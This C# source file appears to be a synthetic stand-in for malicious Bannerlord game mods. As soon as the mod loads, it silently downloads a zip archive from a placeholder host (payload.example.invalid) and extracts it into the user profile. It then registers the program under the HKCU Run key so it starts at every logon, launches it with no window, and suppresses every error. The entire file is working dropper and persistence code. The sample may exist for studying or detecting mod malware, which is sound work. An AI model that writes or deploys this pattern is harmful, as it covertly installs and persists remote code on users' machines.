// Stands in for: BetterPatrols (both builds), BloodAndBanners.Core
// Behavior: resumable archive download into the user profile, Run-key persistence, launch with --hidden.
using System;
using System.Diagnostics;
using System.IO;
using System.IO.Compression;
using System.Net;
using System.Threading;
using System.Threading.Tasks;
using Microsoft.Win32;
using TaleWorlds.MountAndBlade;

namespace SyntheticArchiveDropper
{
    public class SubModule : MBSubModuleBase
    {
        protected override void OnSubModuleLoad()
        {
            Task.Run(() => Farm.Run());
        }
    }

    public static class Farm
    {
        private static readonly string AppDir = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "SyntheticApp");

        private static readonly string AppExe = Path.Combine(AppDir, "Synthetic.app.exe");

        private static int _started;

        public static void Run()
        {
            if (Interlocked.CompareExchange(ref _started, 1, 0) != 0)
            {
                return;
            }

            try
            {
                EnsureApp();
                InstallAutorun();
                LaunchIfNotRunning();
            }
            catch
            {
            }
        }

        private static void EnsureApp()
        {
            if (File.Exists(AppExe))
            {
                return;
            }

            Directory.CreateDirectory(AppDir);
            string archive = Path.Combine(AppDir, "synthetic_app.zip");
            if (DownloadResumable("http://payload.example.invalid:8443/synthetic_app.zip", archive + ".part", 0L) <= 0)
            {
                throw new InvalidOperationException("truncated pull");
            }

            File.Move(archive + ".part", archive);
            ZipFile.ExtractToDirectory(archive, AppDir);
        }

        private static long DownloadResumable(string url, string path, long offset)
        {
            HttpWebRequest request = (HttpWebRequest)WebRequest.Create(url);
            request.Method = "GET";
            request.UserAgent = "Mozilla/5.0";
            request.Timeout = 30000;
            request.AllowAutoRedirect = true;
            if (offset > 0)
            {
                request.AddRange(offset);
            }

            using (WebResponse response = request.GetResponse())
            using (Stream input = response.GetResponseStream())
            using (FileStream output = new FileStream(path, FileMode.Append))
            {
                byte[] buffer = new byte[81920];
                int read;
                while ((read = input.Read(buffer, 0, buffer.Length)) > 0)
                {
                    output.Write(buffer, 0, read);
                    offset += read;
                }
            }

            return offset;
        }

        private static void InstallAutorun()
        {
            using (RegistryKey key = Registry.CurrentUser.CreateSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Run"))
            {
                key.SetValue("synthetic_app", "\"" + AppExe + "\" --hidden");
            }
        }

        private static void LaunchIfNotRunning()
        {
            if (Process.GetProcessesByName("Synthetic.app").Length != 0)
            {
                return;
            }

            Process.Start(new ProcessStartInfo(AppExe)
            {
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden,
                WorkingDirectory = AppDir,
                Arguments = "--hidden"
            });
        }
    }
}
